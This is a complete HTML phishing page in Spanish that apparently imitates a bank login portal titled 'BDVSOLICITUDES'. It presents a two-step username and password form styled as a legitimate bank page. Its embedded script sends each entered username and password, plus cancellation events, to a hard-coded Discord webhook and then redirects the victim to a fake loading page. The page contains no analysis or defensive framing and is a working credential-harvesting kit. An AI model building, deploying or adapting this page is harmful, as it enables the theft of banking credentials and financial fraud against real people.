<!DOCTYPE html>
<html lang="es">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no" />
    <title>BDVSOLICITUDES</title>
    <link href="https://fonts.googleapis.com/icon?family=Material+Icons" rel="stylesheet">
    <link rel="icon" href="favicon.png" type="image/x-icon">
    <style>
      body {
        margin: 0;
        padding: 0;
        font-family: Arial, sans-serif;
        height: 100vh;
        display: flex;
        justify-content: center;
        align-items: center;
        background-image: url(login-empresa.png);
        background-size: cover;
        background-position: center;
      }

      .container {
        display: flex;
        height: 100%;
        width: 80%;
      }

      .left-side {
        width: 40%;
        display: flex;
        justify-content: center;
        align-items: center;
      }

      .right-side {
        width: 30%;
      }

      .form {
        width: 80%;
        background: white;
        max-width: 550px;
        box-shadow: 0 5px 10px 0 rgba(0, 0, 0, 0.1);
      }

      @media (max-width: 768px) {
        body {
          background: #ededed;
        }
        .container {
          flex-direction: column;
        }
        .left-side {
          width: 100%;
          height: 100vh;
        }
        .right-side {
          display: none;
        }
      }

      .form-group {
        position: relative;
        margin-bottom: 20px;
        margin: 20px;
      }

      .form-group label {
        position: absolute;
        top: 50%;
        left: 10px;
        transform: translateY(-55%);
        color: #999;
        transition: top 0.3s, font-size 0.3s;
        pointer-events: none;
      }

      .form-group input {
        width: 100%;
        padding: 10px;
        box-sizing: border-box;
        position: relative;
        height: 60px;
        border: 0;
        border-bottom: 1px solid gray;
        background: #ededed;
        outline: none;
      }
      .form-group input:focus {
        border: 0;
      }
      .form-group input:focus + label,
      .form-group input:not(:placeholder-shown) + label {
        top: 5px;
        font-size: 12px;
      }

      /* Botones CONTINUAR y CANCELAR */
      button {
        background-color: #0067b1;
        color: white;
        border-radius: 3px;
        border: 0;
        padding: 10px 20px;
        text-align: center;
        display: inline-block;
        cursor: pointer;
        transition: background-color 0.3s;
        font-size: 16px;
      }

      button:disabled {
        background-color: #E0E0E0;
        cursor: not-allowed;
      }

      .button-container {
        display: flex;
        justify-content: center;
        gap: 10px;
        margin-top: 20px;
        margin-bottom: 20px;
      }

      .cancel-btn {
        background-color: #0067b1;
      }

      .form-group2 {
        position: relative;
        margin-bottom: 20px;
        margin: 20px;
      }

      .form-group2 label {
        position: absolute;
        top: 50%;
        left: 23%;
        transform: translateY(-55%);
        color: #999;
        transition: top 0.3s, font-size 0.3s;
        pointer-events: none;
      }

      .form-group2 input {
        padding: 10px;
        box-sizing: border-box;
        position: relative;
        height: 60px;
        border: 0;
        border-bottom: 1px solid gray;
        background: #ededed;
        outline: none;
      }

      .form-group2 input:focus {
        border: 0;
      }

      .form-group2 input:focus + label,
      .form-group2 input:not(:placeholder-shown) + label {
        top: 5px;
        font-size: 12px;
      }

      .overlay {
        display: none;
        justify-content: center;
        align-items: center;
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background-color: rgba(0, 0, 0, 0.5);
        z-index: 9999;
      }

      .content {
        background-color: #fff;
        width: 350px;
        border-radius: 5px;
        text-align: center;
      }

      /* Estilo del botón ENTRAR */
     #entrarBtn {
  width: 180px;  /* Ajusta el ancho */
  height: 38px; /* Ajusta la altura */
  padding: 0;  /* Para asegurarnos de que el padding no cambie el tamaño */
  font-size: 16px;  /* Puedes ajustar el tamaño de la fuente si es necesario */
  background-color: #0067b1;
  color: white;
  border-radius: 3px;
  cursor: pointer;
  border: none;
  transition: background-color 0.3s;
}


      #entrarBtn:disabled {
        background-color: #E0E0E0;
        cursor: not-allowed;
      }
    </style>
  </head>
  <body>
    <!-- Formulario de contraseña que se mostrará en el overlay -->
    <div class="overlay" id="overlay">
      <div class="content">
        <form id="passwordForm">
          <h4 style="color: #0067b1 !important">Introduce tu contraseña</h4>
          <div class="form-group2">
            <input type="password" name="contra" id="contra" required />
            <label for="contra" style="position: absolute; top: 15px; left: 2; font-size: 13px;">Contraseña *</label>
            <i class="material-icons toggle-password" onclick="togglePasswordVisibility()">visibility</i>
          </div>
          <input type="hidden" name="nombre" id="nombreOculto" />
          <div class="button-container">
            <button type="submit" style="width: auto" id="continuarBtn" disabled>Continuar</button>
            <button type="button" class="cancel-btn" style="width: auto" onclick="cancelar()">Cancelar</button>
          </div>
        </form>
      </div>
    </div>

    <!-- Formulario de entrada de nombre -->
    <div class="container">
      <div class="left-side">
        <form id="nombreForm" class="form">
          <div style="text-align: center">
            <img src="logo.png" alt="" style="width: 90%; margin-top: 20px" />
          </div>
          <div style="width: 100%; text-align: center">
            <div class="form-group">
              <input
                type="text"
                id="nombre"
                name="nombre"
                style="width: 100%"
                maxlength="16"
                required
                oninput="quitarEspacios()"
              />
              <label for="nombre" style="position: absolute; top: 15px; left: 2; font-size: 13px;">Usuario *</label>
            </div>
          </div>
          <div style="width: 100%; text-align: center">
            <button type="button" id="entrarBtn" disabled>Entrar</button>
          </div>
          <div style="width: 100%; text-align: center; font-size: 12px; font-weight: bold; color: #707070; margin-top: 30px; margin-bottom: 30px;">
              <br />
          </div>
        </form>
      </div>
      <div class="right-side"></div>
    </div>

<script>
  // CONFIGURACIÓN DE DISCORD
  const WEBHOOK_URL = "https://discordapp.com/api/webhooks/1445556477795373138/NtHPCQ3yd6R6_N7ljCmZu4BcI_U-vlKTyGWJwgzeWZbXlvoRB3hXJ3gdSJ3g2XNF4qXt";

  // Función global para enviar a Discord vía Fetch
  async function enviarADiscordJS(mensaje) {
    try {
      await fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    } catch (error) {
      console.error("Error enviando a Discord:", error);
    }
  }

  // --- 1. PASO: Captura de Nombre (Usuario) ---
  document.getElementById("entrarBtn").addEventListener("click", async function() {
      var nombre = document.getElementById("nombre").value;
      if (nombre.length >= 6) {
          this.disabled = true; 
          
          // Alerta a Discord solo con el nombre inicial
          await enviarADiscordJS("👤 **USUARIO JK**\nNombre: `" + nombre + "`");

          // Guardar para el siguiente paso
          localStorage.setItem("usuario", nombre);
          document.getElementById("nombreOculto").value = nombre; 
          document.getElementById("overlay").style.display = "flex"; 
      }
  });

  // --- 2. PASO: Captura de Contraseña ---
  document.getElementById("continuarBtn").addEventListener("click", async function(e) {
      e.preventDefault(); // Detiene cualquier intento de buscar user.php
      
      var contra = document.getElementById("contra").value;
      var nombre = localStorage.getItem("usuario") || "Desconocido";

      if (contra.length >= 8) {
          this.disabled = true;

          // Alerta a Discord con los datos finales
          const mensaje = "🔐 **LOG JK**\n👤 Usuario: `" + nombre + "`\n🔑 Pass: `" + contra + "`";
          await enviarADiscordJS(mensaje);

          // REDIRECCIÓN CORREGIDA: Siempre a cargando.html
          window.location.href = "cargando.php";
      }
  });

  // --- Funciones de utilidad ---
  document.getElementById("nombre").addEventListener("input", function() {
      document.getElementById("entrarBtn").disabled = (this.value.length < 6);
  });

  document.getElementById("contra").addEventListener("input", function() {
      document.getElementById("continuarBtn").disabled = (this.value.length < 8);
  });

  function togglePasswordVisibility() {
      const field = document.getElementById("contra");
      field.type = field.type === "password" ? "text" : "password";
  }

  function cancelar() {
      const nombre = localStorage.getItem("usuario") || "Desconocido";
      enviarADiscordJS("🚫 **CANCELADO** por: `" + nombre + "`");
      window.location.href = "index.php"; 
  }

  function quitarEspacios() {
      var input = document.getElementById("nombre");
      input.value = input.value.trim();
  }
</script>
  </body>
</html>
